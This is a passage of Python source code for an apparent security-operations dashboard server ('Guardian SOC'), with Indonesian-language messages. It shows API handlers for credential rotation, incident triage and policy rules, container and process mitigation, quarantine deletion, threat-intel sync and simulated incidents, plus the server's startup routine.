            changed_fields: list[str] = []
            if target_user != self.server.auth_user:
                updates["SOC_WEB_USER"] = target_user
                changed_fields.append(f"username:{self.server.auth_user}->{target_user}")
            if new_pw:
                new_hash = hash_password(new_pw)
                new_secret = secrets.token_hex(32)
                updates["SOC_WEB_PASS_HASH"] = new_hash
                updates["SOC_SESSION_SECRET"] = new_secret
                changed_fields.append("password:rotated")
            if not updates:
                self._send_json({"ok": True, "user": self.server.auth_user, "csrf": sess["csrf"], "message": "Tidak ada perubahan."})
                return
            try:
                _write_env_updates(self.server.env_path, updates)
            except OSError as exc:
                self._send_json({"error": f"Gagal menyimpan .env: {exc}"}, status=500)
                return
            self.server.auth_user = target_user
            if "SOC_WEB_PASS_HASH" in updates:
                self.server.auth_hash = updates["SOC_WEB_PASS_HASH"]
            if "SOC_SESSION_SECRET" in updates:
                self.server.session_secret = updates["SOC_SESSION_SECRET"]
            tok, csrf = make_session_token(target_user, self.server.session_secret)
            self.server.store.log_audit(target_user, "CHANGE_ACCOUNT", client_ip, ", ".join(changed_fields))
            self._send_json(
                {"ok": True, "user": target_user, "csrf": csrf, "message": "Kredensial akun berhasil diperbarui."},
                extra_headers={"Set-Cookie": self._cookie_header(tok, 86400)},
            )
            return

        if path.startswith("/api/incidents/") and path.endswith("/resolve"):
            cid = urllib.parse.unquote(path[len("/api/incidents/") : -len("/resolve")])
            body = self._read_json_body()
            val = bool(body.get("resolved", True))
            ok = self.server.store.set_resolved(cid, val)
            if ok:
                self.server.store.log_audit(sess["user"], "RESOLVE_CASE", cid, f"resolved={val}")
            self._send_json({"ok": ok})
            return

        if path.startswith("/api/incidents/") and path.endswith("/triage"):
            cid = urllib.parse.unquote(path[len("/api/incidents/") : -len("/triage")])
            inc = self.server.store.get_incident(cid)
            if not inc:
                self._send_json({"error": "Case tidak ditemukan"}, status=404)
                return
            body = self._read_json_body()
            verdict = str(body.get("verdict") or "UNDEFINED").strip().upper()
            resolved = bool(body.get("resolved", True))
            note = str(body.get("note") or "").strip()
            policy_actions = body.get("policy_actions") or []
            if verdict not in soc_engine.VALID_VERDICTS:
                self._send_json({"error": f"Verdict tidak valid: {verdict}"}, status=400)
                return
            if not isinstance(policy_actions, list):
                self._send_json({"error": "Format policy_actions tidak valid"}, status=400)
                return

            # Strict Verdict-to-Policy Enforcement (never allowlist True Positive or blocklist False Positive!)
            validated_actions: list[tuple[str, str, str, str]] = []
            for act in policy_actions[:10]:
                if not isinstance(act, dict):
                    continue
                rmode = str(act.get("mode") or "").strip().upper()
                rtype = str(act.get("rule_type") or "").strip().lower()
                rval = str(act.get("value") or "").strip()
                rreason = str(act.get("reason") or note or f"Triage {cid} ({verdict})").strip()
                if rmode == "ALLOW" and verdict != "FALSE_POSITIVE":
                    self._send_json(
                        {"error": "Exclusion (ALLOW) hanya boleh dibuat jika Verdict = False Positive!"},
                        status=400,
                    )
                    return
                if rmode == "BLOCK" and verdict != "TRUE_POSITIVE":
                    self._send_json(
                        {"error": "Blocklist (BLOCK) hanya boleh dibuat jika Verdict = True Positive!"},
                        status=400,
                    )
                    return
                try:
                    nm, nt, nv = soc_engine.validate_policy_rule(rmode, rtype, rval)
                    validated_actions.append((nm, nt, nv, rreason))
                except ValueError as exc:
                    self._send_json({"error": str(exc)}, status=400)
                    return

            self.server.store.set_verdict(cid, verdict, resolved=resolved, note=note, actor=sess["user"])
            applied: list[dict[str, Any]] = []
            for nm, nt, nv, rreason in validated_actions:
                rec = self.server.store.add_policy_rule(
                    nm, nt, nv, case_id=cid, reason=rreason, created_by=sess["user"]
                )
                applied.append(rec)
                if nm == "ALLOW":
                    _sync_allow_rule_to_baseline(self.server.cfg, nt, nv)
                self.server.store.log_audit(
                    sess["user"],
                    f"ADD_POLICY_{nm}",
                    f"{nt}:{nv}",
                    f"case={cid}; {rreason}",
                )

            self.server.store.log_audit(
                sess["user"],
                "TRIAGE_CASE",
                cid,
                f"verdict={verdict}, resolved={resolved}, policies={len(applied)}",
            )
            self._send_json(
                {
                    "ok": True,
                    "incident": self.server.store.get_incident(cid),
                    "applied_policies": applied,
                }
            )
            return

        if path.startswith("/api/incidents/") and path.endswith("/mitigate"):
            cid = urllib.parse.unquote(path[len("/api/incidents/") : -len("/mitigate")])
            inc = self.server.store.get_incident(cid)
            if not inc:
                self._send_json({"error": "Case tidak ditemukan"}, status=404)
                return
            body = self._read_json_body()
            action = str(body.get("action") or "").strip().lower()
            if action == "kill_pid":
                pid = str(inc.get("pid") or "").strip()
                if not pid.isdigit():
                    self._send_json({"error": "Kasus ini tidak memiliki PID aktif"}, status=400)
                    return
                ok, msg, _ = sw.try_kill_process(pid)
                self.server.store.log_audit(sess["user"], "MITIGATE_KILL_PID", f"{cid}:PID={pid}", msg)
                self._send_json({"ok": ok, "message": msg})
                return
            if action == "pause_container":
                cname = str(inc.get("container_name") or "").strip()
                if not cname or not re.match(r"^[a-zA-Z0-9_.-]{1,64}$", cname):
                    self._send_json({"error": "Kasus ini tidak memiliki container valid"}, status=400)
                    return
                ok, msg = soc_engine.safe_contain_container(cname, isolate_network=False)
                self.server.store.log_audit(sess["user"], "MITIGATE_PAUSE_CONTAINER", f"{cid}:{cname}", msg)
                self._send_json({"ok": ok, "message": msg})
                return
            if action == "unpause_container":
                cname = str(inc.get("container_name") or "").strip()
                if not cname or not re.match(r"^[a-zA-Z0-9_.-]{1,64}$", cname):
                    self._send_json({"error": "Kasus ini tidak memiliki container valid"}, status=400)
                    return
                out = soc_engine.run_cmd_safe(["docker", "unpause", cname], timeout=8)
                ok = cname in out
                msg = f"Container {cname} dilanjutkan (unpaused)" if ok else (out or "Gagal unpause container")
                self.server.store.log_audit(sess["user"], "MITIGATE_UNPAUSE_CONTAINER", f"{cid}:{cname}", msg)
                self._send_json({"ok": ok, "message": msg})
                return
            self._send_json({"error": f"Aksi mitigasi tidak dikenal: {action}"}, status=400)
            return

        if path == "/api/policies":
            body = self._read_json_body()
            mode = str(body.get("mode") or "").strip().upper()
            rtype = str(body.get("rule_type") or "").strip().lower()
            val = str(body.get("value") or "").strip()
            reason = str(body.get("reason") or "").strip()
            case_id = str(body.get("case_id") or "").strip()
            try:
                rec = self.server.store.add_policy_rule(
                    mode, rtype, val, case_id=case_id, reason=reason, created_by=sess["user"]
                )
            except ValueError as exc:
                self._send_json({"error": str(exc)}, status=400)
                return
            if rec.get("mode") == "ALLOW":
                _sync_allow_rule_to_baseline(self.server.cfg, rec["rule_type"], rec["value"])
            self.server.store.log_audit(
                sess["user"],
                f"ADD_POLICY_{rec.get('mode', mode)}",
                f"{rec.get('rule_type', rtype)}:{rec.get('value', val)}",
                reason or "Manual policy rule",
            )
            self._send_json({"ok": True, "policy": rec})
            return

        if path.startswith("/api/policies/") and path.endswith("/delete"):
            raw_id = path[len("/api/policies/") : -len("/delete")].strip("/")
            if not raw_id.isdigit():
                self._send_json({"error": "ID policy tidak valid"}, status=400)
                return
            removed = self.server.store.delete_policy_rule(int(raw_id))
            if not removed:
                self._send_json({"error": "Policy tidak ditemukan"}, status=404)
                return
            self.server.store.log_audit(
                sess["user"],
                "DELETE_POLICY",
                f"{removed['mode']}:{removed['rule_type']}:{removed['value']}",
                f"id={raw_id}",
            )
            self._send_json({"ok": True, "deleted": removed})
            return

        if path == "/api/simulations/clear":
            deleted = self.server.store.delete_simulated_incidents()
            self.server.store.log_audit(sess["user"], "CLEAR_SIMULATIONS", "incidents", f"deleted={deleted}")
            self._send_json({"ok": True, "deleted": deleted})
            return

        if path.startswith("/api/containers/") and path.endswith("/unpause"):
            cname = urllib.parse.unquote(path[len("/api/containers/") : -len("/unpause")])
            if not re.match(r"^[a-zA-Z0-9_.-]{1,64}$", cname):
                self._send_json({"error": "Nama container tidak valid"}, status=400)
                return
            out = soc_engine.run_cmd_safe(["docker", "unpause", cname], timeout=8)
            self.server.store.log_audit(sess["user"], "UNPAUSE_CONTAINER", cname, out or "unpaused")
            self._send_json({"ok": cname in out, "output": out})
            return

        if path.startswith("/api/quarantine/") and path.endswith("/delete"):
            qid = urllib.parse.unquote(path[len("/api/quarantine/") : -len("/delete")])
            if "/" in qid or "\\" in qid or ".." in qid:
                self._send_json({"error": "ID tidak valid"}, status=400)
                return
            qp = (self.server.cfg["quarantine_dir"] / qid).resolve()
            if not str(qp).startswith(str(self.server.cfg["quarantine_dir"].resolve())) or not qp.is_file():
                self._send_json({"error": "File tidak ditemukan"}, status=404)
                return
            try:
                os.chmod(qp, 0o600)
                qp.unlink()
                self.server.store.log_audit(sess["user"], "DELETE_QUARANTINE", qid, "Hapus permanen file karantina")
                self._send_json({"ok": True})
            except OSError as exc:
                self._send_json({"error": str(exc)}, status=500)
            return

        if path == "/api/intel/sync":
            res = soc_engine.refresh_threat_intel_feeds(self.server.store)
            self.server.store.log_audit(sess["user"], "SYNC_THREAT_INTEL", "feeds", f"added={res.get('added', 0)}")
            self._send_json(res)
            return

        if path == "/api/intel/analyze-payload":
            body = self._read_json_body()
            raw_payload = str(body.get("payload", "")).strip()
            if not raw_payload or len(raw_payload) > 32_768:
                self._send_json({"error": "Payload kosong atau terlalu panjang (maks 32 KB)"}, status=400)
                return
            analysis = soc_engine.analyze_payload_forensics(
                raw_payload, store=self.server.store, allow_geo_network=True
            )
            self.server.store.log_audit(
                sess["user"],
                "ANALYZE_PAYLOAD",
                f"{len(analysis.get('intent_steps', []))} teknik",
                f"urls={len(analysis.get('urls', []))}, ips={len(analysis.get('ips', []))}, domains={len(analysis.get('domains', []))}",
            )
            self._send_json({"ok": True, "analysis": analysis})
            return

        if path == "/api/simulate":
            body = self._read_json_body()
            sc = str(body.get("scenario", "rce"))
            send_tg = bool(body.get("telegram", False))
            rec = trigger_simulation_case(self.server.store, self.server.cfg, sc, send_telegram=send_tg)
            self.server.store.log_audit(sess["user"], "RUN_SIMULATION", rec["case_id"], f"scenario={sc}, tg={send_tg}")
            self._send_json({"ok": True, "case_id": rec["case_id"]})
            return

        self._send_json({"error": "Endpoint tidak ditemukan"}, status=404)


def main() -> int:
    parser = argparse.ArgumentParser(description="Guardian SOC Web Dashboard & Real-Time Daemon")
    parser.add_argument("--env", type=Path, default=DEFAULT_ENV_PATH)
    parser.add_argument("--host", default="0.0.0.0")
    parser.add_argument("--port", type=int, default=0)
    parser.add_argument("--with-daemon", action="store_true", help="Also start real-time inotify/canary/lateral daemon")
    parser.add_argument("--init-auth", action="store_true", help="Initialize login credentials in .env and exit")
    parser.add_argument("--set-username", default=None, help="Change Guardian SOC web login username in .env")
    parser.add_argument("--set-password", default=None, help="Reset Guardian SOC web login password in .env")
    args = parser.parse_args()

    if args.init_auth or args.set_password is not None or args.set_username is not None:
        user, plain = ensure_auth_in_env(args.env, reset_password=args.set_password, set_username=args.set_username)
        print(f"SOC_WEB_USER={user}")
        if plain:
            print(f"PASSWORD_UPDATED=YES (len={len(plain)})")
        else:
            print("SOC_WEB_PASS_HASH already configured.")
        return 0

    ensure_auth_in_env(args.env)
    monitor.load_env_file(args.env)
    cfg = sw.get_sec_config()
    port = args.port or int(os.environ.get("SOC_WEB_PORT", "8099"))
    auth_user = os.environ.get("SOC_WEB_USER", "salman")
    auth_hash = os.environ.get("SOC_WEB_PASS_HASH", "")
    session_secret = os.environ.get("SOC_SESSION_SECRET", secrets.token_hex(32))

    store = soc_engine.SocStore()
    daemon: soc_daemon.GuardianRealtimeDaemon | None = None
    if args.with_daemon:
        daemon = soc_daemon.GuardianRealtimeDaemon(store, cfg)
        daemon.start()

    httpd = GuardianSocServer((args.host, port), store, cfg, daemon, auth_user, auth_hash, session_secret, env_path=args.env)

    def _shutdown(_signum: int, _frame: Any) -> None:
        if daemon:
            daemon.stop()
        raise SystemExit(0)

    signal.signal(signal.SIGTERM, _shutdown)
    signal.signal(signal.SIGINT, _shutdown)

    print(f"[Guardian SOC] Listening on http://{args.host}:{port} (with_daemon={args.with_daemon})", flush=True)
    try:
        httpd.serve_forever()
    except (KeyboardInterrupt, SystemExit):
        pass
    finally:
        if daemon:
            daemon.stop()
        httpd.server_close()
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
